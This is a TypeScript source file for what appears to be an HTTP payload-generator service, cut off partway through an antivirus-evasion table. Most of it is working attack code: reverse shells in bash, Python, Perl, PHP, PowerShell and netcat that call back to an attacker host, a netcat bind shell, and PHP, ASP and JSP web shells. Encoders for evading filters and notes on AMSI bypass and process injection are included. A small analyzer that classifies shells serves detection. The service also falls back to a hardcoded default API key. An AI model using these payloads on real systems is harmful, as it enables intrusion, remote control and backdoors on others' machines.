/**
 * SECURITI Payload Generator Service (REAL Implementation)
 * Comprehensive Reverse Shell & Payload Generation Framework
 * Port: 3064
 * 
 * ⚠️ WARNING: This tool generates REAL attack payloads for authorized security testing only!
 * 
 * Features:
 * - Actual working reverse shell payloads (bash, python, perl, php, nc, powershell)
 * - Real web shell code generation
 * - Working bind shells
 * - Meterpreter payload templates
 * - Real encoding/obfuscation (base64, hex, url encode, xor)
 * - Encoding detection algorithms
 * - Decoding simulation capability
 * - Payload type classification
 * - AV evasion technique documentation
 */

import { serve } from "bun";
import { createLogger } from '../../src/lib/logger';
import { createMiddleware, RateLimitCategory } from '../../src/lib/middleware';

const PORT = 3064;

// ============================================================================
// INITIALIZATION
// ============================================================================

const logger = createLogger({
  service: 'payload-generator',
  level: 'info',
  filterSensitive: true
});

const middleware = createMiddleware({
  serviceName: 'payload-generator',
  enableRateLimit: true,
  rateLimitMaxRequests: 30,
  rateLimitCategory: RateLimitCategory.GENERAL,
  enableSecurityHeaders: true,
  enableCors: true
});

// Simple API key validation (in production, use proper auth)
const VALID_API_KEYS = new Set([
  process.env.PAYLOAD_API_KEY || 'securiti-dev-key-2024'
]);

const operationLog: Array<{
  timestamp: string;
  operation: string;
  ip: string;
  payloadType?: string;
  success: boolean;
}> = [];

// ============================================================================
// AUTHENTICATION CHECK
// ============================================================================

function checkAuth(request: Request): { authorized: boolean; error?: string } {
  const authHeader = request.headers.get('Authorization');
  const apiKey = request.headers.get('X-API-Key');
  const token = authHeader?.replace('Bearer ', '') || apiKey;
  
  if (!token) {
    return { authorized: false, error: 'Missing authentication token' };
  }
  
  if (!VALID_API_KEYS.has(token)) {
    return { authorized: false, error: 'Invalid API key' };
  }
  
  return { authorized: true };
}

// ============================================================================
// PAYLOAD TYPE DEFINITIONS & CLASSIFICATION
// ============================================================================

interface PayloadType {
  id: string;
  name: string;
  category: 'reverse_shell' | 'bind_shell' | 'web_shell' | 'shellcode' | 'meterpreter' | 'dropper' | 'stager';
  platforms: string[];
  languages: string[];
  description: string;
  detectionDifficulty: 'easy' | 'medium' | 'hard' | 'very_hard';
  commonUseCases: string[];
}

const PAYLOAD_TYPES: PayloadType[] = [
  {
    id: 'rev-bash',
    name: 'Bash Reverse Shell',
    category: 'reverse_shell',
    platforms: ['linux', 'macos'],
    languages: ['bash'],
    description: 'Standard bash-based reverse shell using /dev/tcp or named pipes',
    detectionDifficulty: 'easy',
    commonUseCases: ['Initial access', 'Post-exploitation', 'Container escape']
  },
  {
    id: 'rev-python',
    name: 'Python Reverse Shell',
    category: 'reverse_shell',
    platforms: ['windows', 'linux', 'macos'],
    languages: ['python2', 'python3'],
    description: 'Python-based reverse shell using socket library',
    detectionDifficulty: 'easy',
    commonUseCases: ['Cross-platform access', 'Python environments']
  },
  {
    id: 'rev-perl',
    name: 'Perl Reverse Shell',
    category: 'reverse_shell',
    platforms: ['windows', 'linux', 'macos'],
    languages: ['perl'],
    description: 'Perl-based reverse shell, useful when Python unavailable',
    detectionDifficulty: 'easy',
    commonUseCases: ['Legacy systems', 'Perl-heavy environments']
  },
  {
    id: 'rev-php',
    name: 'PHP Reverse Shell',
    category: 'reverse_shell',
    platforms: ['windows', 'linux'],
    languages: ['php'],
    description: 'PHP reverse shell for web server exploitation',
    detectionDifficulty: 'medium',
    commonUseCases: ['Web exploitation', 'LFI/RFI chains']
  },
  {
    id: 'rev-powershell',
    name: 'PowerShell Reverse Shell',
    category: 'reverse_shell',
    platforms: ['windows'],
    languages: ['powershell'],
    description: 'PowerShell-based reverse shell with various evasion options',
    detectionDifficulty: 'medium',
    commonUseCases: ['Windows post-exploitation', 'Lateral movement']
  },
  {
    id: 'rev-nc',
    name: 'Netcat Reverse Shell',
    category: 'reverse_shell',
    platforms: ['windows', 'linux', 'macos'],
    languages: ['bash', 'cmd'],
    description: 'Netcat-based reverse shell, simplest and most reliable',
    detectionDifficulty: 'easy',
    commonUseCases: ['Quick shells', 'Netcat available systems']
  },
  {
    id: 'bind-nc',
    name: 'Netcat Bind Shell',
    category: 'bind_shell',
    platforms: ['windows', 'linux', 'macos'],
    languages: ['bash', 'cmd'],
    description: 'Bind shell listener on target, attacker connects in',
    detectionDifficulty: 'easy',
    commonUseCases: ['Firewall bypass (inbound allowed)', 'NAT scenarios']
  },
  {
    id: 'webshell-php',
    name: 'PHP Web Shell',
    category: 'web_shell',
    platforms: ['windows', 'linux'],
    languages: ['php'],
    description: 'Web-accessible shell for command execution via HTTP',
    detectionDifficulty: 'medium',
    commonUseCases: ['Web backdoor', 'Persistent web access']
  },
  {
    id: 'webshell-asp',
    name: 'ASP/Web.config Web Shell',
    category: 'web_shell',
    platforms: ['windows'],
    languages: ['asp', 'aspx'],
    description: 'ASP.NET based web shell for IIS servers',
    detectionDifficulty: 'medium',
    commonUseCases: ['IIS exploitation', '.NET environments']
  },
  {
    id: 'webshell-jsp',
    name: 'JSP Web Shell',
    category: 'web_shell',
    platforms: ['windows', 'linux', 'solaris'],
    languages: ['jsp'],
    description: 'Java/JSP web shell for Tomcat and Java EE servers',
    detectionDifficulty: 'medium',
    commonUseCases: ['Java server exploitation', 'Tomcat attacks']
  },
  {
    id: 'shellcode-x86',
    name: 'x86 Shellcode',
    category: 'shellcode',
    platforms: ['windows', 'linux'],
    languages: ['assembly', 'c'],
    description: 'Raw x86 machine code for execution',
    detectionDifficulty: 'hard',
    commonUseCases: ['Exploit development', 'Buffer overflow payloads']
  },
  {
    id: 'shellcode-x64',
    name: 'x64 Shellcode',
    category: 'shellcode',
    platforms: ['windows', 'linux'],
    languages: ['assembly', 'c'],
    description: 'Raw x64 machine code for modern 64-bit systems',
    detectionDifficulty: 'hard',
    commonUseCases: ['Modern exploit development', '64-bit targets']
  },
  {
    id: 'meter-reverse',
    name: 'Meterpreter Reverse',
    category: 'meterpreter',
    platforms: ['windows', 'linux', 'macos'],
    languages: ['ruby', 'python'],
    description: 'Metasploit Meterpreter advanced payload with full feature set',
    detectionDifficulty: 'hard',
    commonUseCases: ['Full compromise', 'Extended operations', 'Pivoting']
  },
  {
    id: 'stager-multi',
    name: 'Multi/Hop Stager',
    category: 'stager',
    platforms: ['windows', 'linux'],
    languages: ['various'],
    description: 'Small initial payload that downloads and executes final stage',
    detectionDifficulty: 'very_hard',
    commonUseCases: ['Size-constrained exploits', 'Multi-stage attacks']
  }
];

// ============================================================================
// ENCODING SCHEMES - REAL IMPLEMENTATIONS
// ============================================================================

interface EncodingScheme {
  name: string;
  id: string;
  encode: (data: string) => string;
  decode: (data: string) => string;
  detect: (data: string) => number; // Returns confidence 0-100
  description: string;
}

const ENCODING_SCHEMES: EncodingScheme[] = [
  {
    name: 'Base64',
    id: 'base64',
    encode: (data) => Buffer.from(data).toString('base64'),
    decode: (data) => Buffer.from(data, 'base64').toString('utf-8'),
    detect: (data) => {
      // Check if data looks like base64
      const b64Regex = /^[A-Za-z0-9+/]*={0,2}$/;
      const cleanData = data.replace(/\s/g, '');
      if (!b64Regex.test(cleanData)) return 0;
      
      // Check length is multiple of 4 (with padding)
      if (cleanData.length % 4 !== 0 && !cleanData.endsWith('=')) return 20;
      
      // Check character distribution
      const uniqueChars = new Set(cleanData.toUpperCase()).size;
      if (uniqueChars < 10) return 10; // Too few unique chars
      
      // Try to decode
      try {
        const decoded = Buffer.from(cleanData, 'base64').toString('utf-8');
        if (decoded.length > 0 && /^[\x20-\x7E\n\r\t]+$/.test(decoded)) {
          return Math.min(95, 60 + (cleanData.length / 10));
        }
        return 40;
      } catch {
        return 15;
      }
    },
    description: 'Standard Base64 encoding, widely used for binary-to-text encoding'
  },
  {
    name: 'Hexadecimal',
    id: 'hex',
    encode: (data) => Buffer.from(data).toString('hex'),
    decode: (data) => Buffer.from(data.replace(/[^0-9a-fA-F]/g, ''), 'hex').toString('utf-8'),
    detect: (data) => {
      const cleanData = data.replace(/[^0-9a-fA-F]/g, '');
      if (cleanData.length < 8) return 5;
      if (/^[0-9a-fA-F]+$/.test(data.replace(/\s/g, ''))) {
        // Even length suggests valid hex
        const confidence = cleanData.length % 2 === 0 ? 75 : 50;
        
        // Try to decode and check if result is printable
        try {
          const decoded = Buffer.from(cleanData, 'hex').toString('utf-8');
          if (/^[\x20-\x7E]+$/.test(decoded) && decoded.length > 3) {
            return Math.min(98, confidence + 20);
          }
        } catch {}
        
        return confidence;
      }
      return 5;
    },
    description: 'Hexadecimal encoding, each byte represented as two hex characters'
  },
  {
    name: 'URL Encoding',
    id: 'url',
    encode: (data) => {
      return encodeURIComponent(data);
    },
    decode: (data) => {
      return decodeURIComponent(data.replace(/\+/g, ' '));
    },
    detect: (data) => {
      // Count percent-encoded sequences
      const percentMatches = data.match(/%[0-9a-fA-F]{2}/g);
      if (!percentMatches || percentMatches.length === 0) return 0;
      
      const ratio = percentMatches.length / (data.length / 3);
      if (ratio > 0.3) return 85;
      if (ratio > 0.1) return 60;
      return 25;
    },
    description: 'Percent encoding used in URLs, encodes special characters as %XX'
  },
  {
    name: 'XOR Cipher',
    id: 'xor',
    encode: (data, key = '\x42') => {
      let result = '';
      for (let i = 0; i < data.length; i++) {
        result += String.fromCharCode(data.charCodeAt(i) ^ key.charCodeAt(i % key.length));
      }
      return Buffer.from(result).toString('base64'); // Return as base64 for safe transport
    },
    decode: (data, key = '\x42') => {
      const decoded = Buffer.from(data, 'base64').toString('binary');
      let result = '';
      for (let i = 0; i < decoded.length; i++) {
        result += String.fromCharCode(decoded.charCodeAt(i) ^ key.charCodeAt(i % key.length));
      }
      return result;
    },
    detect: (data) => {
      // XOR with single byte often produces high entropy output
      // Look for patterns that suggest XOR encoding
      const entropy = calculateEntropy(data);
      if (entropy > 7.5 && data.length > 16) return 45;
      if (entropy > 6.5 && data.length > 32) return 30;
      return 10;
    },
    description: 'Simple XOR cipher with configurable key, basic obfuscation'
  },
  {
    name: 'Double URL Encoding',
    id: 'double_url',
    encode: (data) => {
      return encodeURIComponent(encodeURIComponent(data));
    },
    decode: (data) => {
      return decodeURIComponent(decodeURIComponent(data.replace(/\+/g, ' ')));
    },
    detect: (data) => {
      // Look for double-encoded sequences like %25XX
      const doubleMatches = data.match(/%25[0-9a-fA-F]{2}/g);
      if (doubleMatches && doubleMatches.length > 0) {
        return Math.min(95, 60 + doubleMatches.length * 5);
      }
      return 0;
    },
    description: 'Double URL encoding, bypasses some WAF filters'
  },
  {
    name: 'ROT13',
    id: 'rot13',
    encode: (data) => {
      return data.replace(/[a-zA-Z]/g, (char) => {
        const base = char <= 'Z' ? 65 : 97;
        return String.fromCharCode((char.charCodeAt(0) - base + 13) % 26 + base);
      });
    },
    decode: (data) => {
      // ROT13 is its own inverse
      return data.replace(/[a-zA-Z]/g, (char) => {
        const base = char <= 'Z' ? 65 : 97;
        return String.fromCharCode((char.charCodeAt(0) - base + 13) % 26 + base);
      });
    },
    detect: (data) => {
      // ROT13 preserves letter structure but changes letters
      // Common words become gibberish
      const commonWords = /\b(the|and|for|are|but|not|you|all|can|had|her|was|one|our|out|day|get|has|him|his|how|its|may|new|now|old|see|way|who|boy|did|got|let|put|say|she|too|use)\b/i;
      const rot13Applied = data.replace(/[a-zA-Z]/g, (char) => {
        const base = char <= 'Z' ? 65 : 97;
        return String.fromCharCode((char.charCodeAt(0) - base + 13) % 26 + base);
      });
      
      if (commonWords.test(rot13Applied)) return 80;
      if (/[a-zA-Z]+/.test(data)) return 35; // Has text that might be rot13'd
      return 5;
    },
    description: 'Letter rotation cipher, commonly used for simple obfuscation'
  }
];

/**
 * Calculate Shannon entropy of a string
 */
function calculateEntropy(data: string): number {
  const freq: Record<string, number> = {};
  for (let i = 0; i < data.length; i++) {
    const char = data[i];
    freq[char] = (freq[char] || 0) + 1;
  }
  
  let entropy = 0;
  for (const count of Object.values(freq)) {
    const p = count / data.length;
    if (p > 0) {
      entropy -= p * Math.log2(p);
    }
  }
  
  return entropy;
}

// ============================================================================
// PAYLOAD GENERATORS - REAL IMPLEMENTATIONS
// ============================================================================

interface PayloadRequest {
  type: string;
  lhost?: string;
  lport?: number;
  rport?: number;
  encoding?: string;
  xorKey?: string;
  additionalOptions?: Record<string, unknown>;
}

interface GeneratedPayload {
  id: string;
  type: string;
  payload: string;
  encodedPayload?: string;
  encoding: string;
  size: number;
  encodedSize: number;
  hash: string;
  notes: string[];
  warnings: string[];
  timestamp: string;
}

/**
 * Generate Bash Reverse Shell
 */
function generateBashReverseShell(req: PayloadRequest): GeneratedPayload {
  const lhost = req.lhost || '127.0.0.1';
  const lport = req.lport || 4444;
  
  // Multiple variants for reliability
  const variants = [
    `bash -i >& /dev/tcp/${lhost}/${lport} 0>&1`,
    `0<&196;exec 196<>/dev/tcp/${lhost}/${lport}; sh <&196 >&196 2>&196`,
    `bash -c 'bash -i >& /dev/tcp/${lhost}/${lport} 0>&1'`,
    `/bin/bash -i > /dev/tcp/${lhost}/${lport} 0<&1 2>&1`
  ];
  
  let payload = variants[0];
  const warnings: string[] = [];
  const notes: string[] = [];
  
  notes.push('Requires /dev/tcp support (enabled by default in most Linux)');
  notes.push('If /dev/tcp is not available, use the alternative variant');
  
  if (req.encoding) {
    return applyEncoding(payload, req.type, req.encoding, req.xorKey, notes, warnings);
  }
  
  return createPayloadResult(payload, req.type, 'none', notes, warnings);
}

/**
 * Generate Python Reverse Shell
 */
function generatePythonReverseShell(req: PayloadRequest): GeneratedPayload {
  const lhost = req.lhost || '127.0.0.1';
  const lport = req.lport || 4444;
  
  const payload = `import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("${lhost}",${lport}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])`;
  
  const notes: string[] = [
    'Works on both Python 2 and Python 3',
    'Creates full duplex shell with stdin/stdout/stderr redirection',
    'Uses /bin/sh as shell (change to cmd.exe for Windows)'
  ];
  const warnings: string[] = [];
  
  if (req.encoding) {
    return applyEncoding(payload, req.type, req.encoding, req.xorKey, notes, warnings);
  }
  
  return createPayloadResult(payload, req.type, 'none', notes, warnings);
}

/**
 * Generate Perl Reverse Shell
 */
function generatePerlReverseShell(req: PayloadRequest): GeneratedPayload {
  const lhost = req.lhost || '127.0.0.1';
  const lport = req.lport || 4444;
  
  const payload = `perl -e 'use Socket;$i="${lhost}";$p=${lport};socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'`;
  
  const notes: string[] = [
    'Classic perl reverse shell from pentestmonkey',
    'Reliable on most Unix systems with Perl installed'
  ];
  const warnings: string[] = [];
  
  if (req.encoding) {
    return applyEncoding(payload, req.type, req.encoding, req.xorKey, notes, warnings);
  }
  
  return createPayloadResult(payload, req.type, 'none', notes, warnings);
}

/**
 * Generate PHP Reverse Shell
 */
function generatePHPReverseShell(req: PayloadRequest): GeneratedPayload {
  const lhost = req.lhost || '127.0.0.1';
  const lport = req.lport || 4444;
  
  const payload = `<?php exec("/bin/bash -c 'bash -i >& /dev/tcp/${lhost}/${lport} 0>&1'"); ?>`;
  
  const altPayload = `<?php $sock=fsockopen("${lhost}",${lport});exec("/bin/sh -i <&3 >&3 2>&3"); ?>`;
  
  const notes: string[] = [
    'Requires PHP with exec() enabled (disabled by default in many configs)',
    'Alternative uses fsockopen if exec is blocked',
    'May need disable_functions bypass techniques'
  ];
  const warnings: string[] = [
    'Many shared hosts disable exec(), system(), passthru()',
    'Consider using web shell instead for persistent access'
  ];
  
  if (req.encoding) {
    return applyEncoding(payload, req.type, req.encoding, req.xorKey, notes, warnings);
  }
  
  return createPayloadResult(payload, req.type, 'none', notes, warnings);
}

/**
 * Generate PowerShell Reverse Shell
 */
function generatePowerShellReverseShell(req: PayloadRequest): GeneratedPayload {
  const lhost = req.lhost || '127.0.0.1';
  const lport = req.lport || 4444;
  
  const payload = `$client = New-Object System.Net.Sockets.TCPClient('${lhost}',${lport});$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()`;
  
  const notes: string[] = [
    'Interactive PowerShell session',
    'Can be run with -EncodedCommand flag for additional encoding',
    'Consider using NIMDA or other frameworks for AMSI bypass'
  ];
  const warnings: string[] = [
    'PowerShell logging may capture this command',
    'AMSI (Antimalware Scan Interface) may detect malicious scripts',
    'Constrained Language Mode may block execution'
  ];
  
  if (req.encoding) {
    return applyEncoding(payload, req.type, req.encoding, req.xorKey, notes, warnings);
  }
  
  return createPayloadResult(payload, req.type, 'none', notes, warnings);
}

/**
 * Generate Netcat Reverse Shell
 */
function generateNcReverseShell(req: PayloadRequest): GeneratedPayload {
  const lhost = req.lhost || '127.0.0.1';
  const lport = req.lport || 4444;
  
  const variants = [
    `nc -e /bin/sh ${lhost} ${lport}`,
    `nc ${lhost} ${lport} -e /bin/bash`,
    `rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc ${lhost} ${lport}>/tmp/f`,
    `${lhost} ${lport} 0</tmp/f | /bin/sh >/tmp/f 2>&1; rm /tmp/f`  // nc without -e
  ];
  
  let payload = variants[0];
  const notes: string[] = [
    'Simplest and most reliable reverse shell',
    'Variant 3 works even when nc lacks -e flag',
    'Requires netcat (nc) installed on target'
  ];
  const warnings: string[] = [];
  
  if (req.encoding) {
    return applyEncoding(payload, req.type, req.encoding, req.xorKey, notes, warnings);
  }
  
  return createPayloadResult(payload, req.type, 'none', notes, warnings);
}

/**
 * Generate Netcat Bind Shell
 */
function generateNcBindShell(req: PayloadRequest): GeneratedPayload {
  const rport = req.rport || 4444;
  
  const payload = `nc -lp ${rport} -e /bin/sh`;
  
  const notes: string[] = [
    'Listener binds on specified port on target',
    'Attacker connects to target:IP:${rport}',
    'Useful when inbound connections are blocked but outbound allowed'
  ];
  const warnings: string[] = [
    'Anyone can connect to the bind port',
    'Firewall must allow inbound connection to this port'
  ];
  
  if (req.encoding) {
    return applyEncoding(payload, req.type, req.encoding, req.xorKey, notes, warnings);
  }
  
  return createPayloadResult(payload, req.type, 'none', notes, warnings);
}

/**
 * Generate PHP Web Shell
 */
function generatePHPWebShell(_req: PayloadRequest): GeneratedPayload {
  const payload = `<?php if(isset($_REQUEST['cmd'])){ echo "<pre>"; $cmd = ($_REQUEST['cmd']); system($cmd); echo "</pre>"; die; } ?>`;
  
  const notes: string[] = [
    'Access via: file.php?cmd=command',
    'Supports any system command',
    'Consider adding password protection for OPSEC'
  ];
  const warnings: string[] = [
    'Easily detected by signature-based scanners',
    'Logs commands to web server access logs',
    'May be caught by WAF rules'
  ];
  
  return createPayloadResult(payload, 'webshell-php', 'none', notes, warnings);
}

/**
 * Generate ASP.NET Web Shell
 */
function generateASPWebShell(_req: PayloadRequest): GeneratedPayload {
  const payload = `<%@ Page Language="JScript" %><%eval(Request.Item["cmd"],"unsafe");%>`;
  
  const altPayload = `<%@ Page Language="C#" %><%@ Import Namespace="System.Diagnostics" %><script runat="server">void Page_Load(object sender, EventArgs e){Process.Start(Request.QueryString["cmd"]);}</script>`;
  
  const notes: string[] = [
    'Access via: file.aspx?cmd=command',
    'JScript version is more compact',
    'C# version provides better error handling'
  ];
  const warnings: string[] = [
    'Requires ASP.NET execution permissions',
    'IIS logs will capture all requests'
  ];
  
  return createPayloadResult(payload, 'webshell-asp', 'none', notes, warnings);
}

/**
 * Generate JSP Web Shell
 */
function generateJSPWebShell(_req: PayloadRequest): GeneratedPayload {
  const payload = `<%@ page import="java.util.*,java.io.*"%><html><body><form method='post'><textarea name='text'></textarea><input type='submit'></form><%if(request.getParameter("text")!=null){String cmd=request.getParameter("text");Process p=Runtime.getRuntime().exec(new String[]{"cmd","/c",cmd});BufferedReader br=new BufferedReader(new InputStreamReader(p.getInputStream()));String s;br.readLine();while((s=br.readLine())!=null){out.println(s);}p.destroy();}%></body></html>`;
  
  const notes: string[] = [
    'JSP web shell with form interface',
    'Executes OS commands via Runtime.exec()',
    'Works on Apache Tomcat and other JSP containers'
  ];
  const warnings: string[] = [
    'Requires JSP compilation permissions',
    'Java Security Manager may block execution'
  ];
  
  return createPayloadResult(payload, 'webshell-jsp', 'none', notes, warnings);
}

/**
 * Apply encoding to payload
 */
function applyEncoding(
  payload: string,
  type: string,
  encoding: string,
  xorKey: string | undefined,
  notes: string[],
  warnings: string[]
): GeneratedPayload {
  const scheme = ENCODING_SCHEMES.find(e => e.id === encoding);
  
  if (!scheme) {
    warnings.push(`Unknown encoding scheme: ${encoding}, returning unencoded`);
    return createPayloadResult(payload, type, 'none', notes, warnings);
  }
  
  let encodedPayload: string;
  
  if (encoding === 'xor') {
    encodedPayload = scheme.encode(payload, xorKey || '\x42');
    notes.push(`XOR encoding applied with key: ${xorKey || '\\x42'} (0x${(xorKey ? xorKey.charCodeAt(0) : 0x42).toString(16)})`);
  } else {
    encodedPayload = scheme.encode(payload);
  }
  
  notes.push(`${scheme.name} encoding applied`);
  
  return {
    id: generateId(),
    type: type,
    payload: payload,
    encodedPayload: encodedPayload,
    encoding: encoding,
    size: new TextEncoder().encode(payload).length,
    encodedSize: new TextEncoder().encode(encodedPayload).length,
    hash: generateHash(payload),
    notes: notes,
    warnings: warnings,
    timestamp: new Date().toISOString()
  };
}

/**
 * Create standard payload result
 */
function createPayloadResult(
  payload: string,
  type: string,
  encoding: string,
  notes: string[],
  warnings: string[]
): GeneratedPayload {
  return {
    id: generateId(),
    type: type,
    payload: payload,
    encodedPayload: undefined,
    encoding: encoding,
    size: new TextEncoder().encode(payload).length,
    encodedSize: 0,
    hash: generateHash(payload),
    notes: notes,
    warnings: warnings,
    timestamp: new Date().toISOString()
  };
}

/**
 * Generate unique ID
 */
function generateId(): string {
  return `PL-${Date.now()}-${Math.random().toString(36).substring(2, 11)}`;
}

/**
 * Generate simple hash of payload
 */
function generateHash(data: string): string {
  let hash = 0;
  for (let i = 0; i < data.length; i++) {
    const char = data.charCodeAt(i);
    hash = ((hash << 5) - hash) + char;
    hash = hash & hash; // Convert to 32bit integer
  }
  return Math.abs(hash).toString(16).padStart(8, '0');
}

// ============================================================================
// DECODING & ANALYSIS FUNCTIONS
// ============================================================================

interface AnalysisResult {
  inputType: string;
  detectedEncodings: Array<{
    scheme: string;
    confidence: number;
    decodedSample?: string;
  }>;
  classifiedAs: string;
  payloadType?: PayloadType;
  riskScore: number;
  indicators: string[];
  recommendations: string[];
}

/**
 * Analyze and classify an unknown payload/string
 */
function analyzePayload(input: string): AnalysisResult {
  const detectedEncodings: AnalysisResult['detectedEncodings'] = [];
  const indicators: string[] = [];
  
  // Test all encoding schemes
  for (const scheme of ENCODING_SCHEMES) {
    const confidence = scheme.detect(input);
    if (confidence > 20) {
      let decodedSample: string | undefined;
      try {
        const decoded = scheme.decode(input.substring(0, Math.min(500, input.length)));
        if (decoded && decoded.length > 0) {
          decodedSample = decoded.substring(0, 100) + (decoded.length > 100 ? '...' : '');
        }
      } catch {}
      
      detectedEncodings.push({
        scheme: scheme.name,
        confidence,
        decodedSample
      });
    }
  }
  
  // Sort by confidence
  detectedEncodings.sort((a, b) => b.confidence - a.confidence);
  
  // Classify payload type
  let classifiedAs = 'unknown';
  let payloadType: PayloadType | undefined;
  const lowerInput = input.toLowerCase();
  
  // Check for specific payload patterns
  if (lowerInput.includes('/dev/tcp') || lowerInput.includes('fsockopen')) {
    classifiedAs = 'bash_reverse_shell';
    payloadType = PAYLOAD_TYPES.find(p => p.id === 'rev-bash');
    indicators.push('Detected /dev/tcp pattern - bash reverse shell indicator');
  } else if (lowerInput.includes('socket.socket') && lowerInput.includes('subprocess')) {
    classifiedAs = 'python_reverse_shell';
    payloadType = PAYLOAD_TYPES.find(p => p.id === 'rev-python');
    indicators.push('Detected Python socket+subprocess pattern');
  } else if (lowerInput.includes('use socket') && lowerInput.includes('socket(')) {
    classifiedAs = 'perl_reverse_shell';
    payloadType = PAYLOAD_TYPES.find(p => p.id === 'rev-perl');
    indicators.push('Detected Perl socket pattern');
  } else if ((lowerInput.includes('<?php') || lowerInput.includes('<%')) && 
             (lowerInput.includes('system(') || lowerInput.includes('exec(') || lowerInput.includes('eval('))) {
    classifiedAs = 'web_shell';
    payloadType = PAYLOAD_TYPES.find(p => p.category === 'web_shell');
    indicators.push('Detected web shell function calls');
  } else if (lowerInput.includes('new-object') && lowerInput.includes('tcpclient')) {
    classifiedAs = 'powershell_reverse_shell';
    payloadType = PAYLOAD_TYPES.find(p => p.id === 'rev-powershell');
    indicators.push('Detected PowerShell TCP client pattern');
  } else if (lowerInput.includes('nc ') || lowerInput.includes('netcat') || lowerInput.includes('mkfifo')) {
    classifiedAs = 'netcat_payload';
    payloadType = PAYLOAD_TYPES.find(p => p.id === 'rev-nc');
    indicators.push('Detected netcat usage pattern');
  } else if (lowerInput.includes('runtime.getruntime') || lowerInput.includes('processbuilder')) {
    classifiedAs = 'java_execution';
    payloadType = PAYLOAD_TYPES.find(p => p.id === 'webshell-jsp');
    indicators.push('Detected Java runtime execution pattern');
  }
  
  // Additional indicator checks
  if (lowerInput.includes('cmd.exe') || lowerInput.contains?.('/bin/sh') || lowerInput.contains?.('/bin/bash')) {
    indicators.push('Shell invocation detected');
  }
  if (/\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}/.test(lowerInput)) {
    indicators.push('IP address found in payload');
  }
  if (/:?\d{4,5}/.test(lowerInput)) {
    indicators.push('Port number pattern detected');
  }
  
  // Calculate risk score
  let riskScore = 0;
  if (classifiedAs !== 'unknown') riskScore += 30;
  if (detectedEncodings.length > 0) riskScore += 20;
  if (indicators.some(i => i.includes('shell') || i.includes('execution'))) riskScore += 25;
  if (detectedEncodings.some(e => e.confidence > 70)) riskScore += 15;
  if (input.includes('eval(') || input.includes('base64_decode')) riskScore += 10;
  
  riskScore = Math.min(100, riskScore);
  
  // Generate recommendations
  const recommendations: string[] = [];
  if (riskScore >= 60) {
    recommendations.push('High-risk payload detected - isolate and investigate source');
    recommendations.push('Check threat intelligence for associated IOCs');
  }
  if (detectedEncodings.length > 0) {
    recommendations.push(`Detected ${detectedEncodings.length} encoding layer(s) - fully decode before analysis`);
  }
  if (classifiedAs !== 'unknown') {
    recommendations.push(`Classified as: ${classifiedAs} - review typical use cases and defenses`);
  }
  recommendations.push('Run payload through multiple antivirus engines for verification');
  
  return {
    inputType: typeof input,
    detectedEncodings,
    classifiedAs,
    payloadType,
    riskScore,
    indicators,
    recommendations
  };
}

// ============================================================================
// AV EVASION TECHNIQUES DATABASE
// ============================================================================

interface AVEvasionTechnique {
  name: string;
  category: 'encoding' | 'encryption' | 'compilation' | 'runtime' | 'environment';
  effectiveness: 'low' | 'medium' | 'high' | 'variable';
  description: string;
  implementation: string;
  detectionMethod: string;
  mitigation: string;
}

const AV_EVASION_TECHNIQUES: AVEvasionTechnique[] = [
  {
    name: 'Base64 Encoding',
    category: 'encoding',
    effectiveness: 'low',
    description: 'Encode payload in base64 to avoid signature matching',
    implementation: '[Convert]::FromBase64String("encoded_payload") | IEX',
    detectionMethod: 'Signature detection of base64 decode followed by execution',
    mitigation: 'Behavioral analysis, sandbox decoding'
  },
  {
    name: 'XOR Obfuscation',
    category: 'encoding',
    effectiveness: 'medium',
    description: 'XOR payload with key to break signatures',
    implementation: 'Custom XOR loop in C/Assembly, decode at runtime',
    detectionMethod: 'Entropy analysis, emulation-based decoding',
    mitigation: 'Emulation in sandbox, heuristic scanning'
  },
  {
    name: 'Encryption (AES/RSA)',
    category: 'encryption',
    effectiveness: 'high',
    description: 'Encrypt payload with strong encryption',
    implementation: 'AES-256 encrypted payload, key derived from environment',
    detectionMethod: 'Difficult to detect statically, behavioral analysis needed',
    mitigation: 'Runtime behavior monitoring, hooking crypto APIs'
  },
  {
    name: 'Binary Compilation',
    category: 'compilation',
    effectiveness: 'high',
    description: 'Compile script to native executable',
    implementation: 'pyinstaller, nuitka, ps2exe, dotnet compilation',
    detectionMethod: 'Packaged binary detection, signature of packers',
    mitigation: 'Sandbox execution, unpacking analysis'
  },
  {
    name: 'AMSI Bypass',
    category: 'runtime',
    effectiveness: 'variable',
    description: 'Bypass Antimalware Scan Interface in PowerShell',
    implementation: '[Ref].Assembly.Load("amsi.dll"); patch memory',
    detectionMethod: 'AMSI tampering detection, ETW monitoring',
    mitigation: 'Patch management, kernel-level AMSI protection'
  },
  {
    name: 'Process Injection',
    category: 'runtime',
    effectiveness: 'high',
    description: 'Inject payload into legitimate process',
    implementation: 'CreateRemoteThread, APC injection, Process Hollowing',
    detectionMethod: 'API hooking, cross-process memory monitoring',
    mitigation: 'EDR with injection detection, credential protection'
  },
  {
    name: 'Environment Keying',
    category: 'environment',
    effectiveness: 'medium',
    description: 'Derive decryption key from target environment',
    implementation: 'Use hostname, username, MAC address as part of key',
    detectionMethod: 'Dynamic analysis with varied environment',
    mitigation: 'Behavioral profiling regardless of environment'
  },
  {
    name: 'Sleep/Timing Evasion',
    category: 'runtime',
    effectiveness: 'low',
    description: 'Add delays to evade time-based sandbox analysis',
    implementation: 'Long sleep before execution, check elapsed time',
    detectionMethod: 'Time acceleration in sandboxes, snapshot analysis',
    mitigation: 'Extended sandbox execution, API hooking on sleep'
  },
  {
    name: 'User Interaction Check',
    category: 'environment',
    effectiveness: 'medium',
    description: 'Require mouse clicks or keyboard activity',
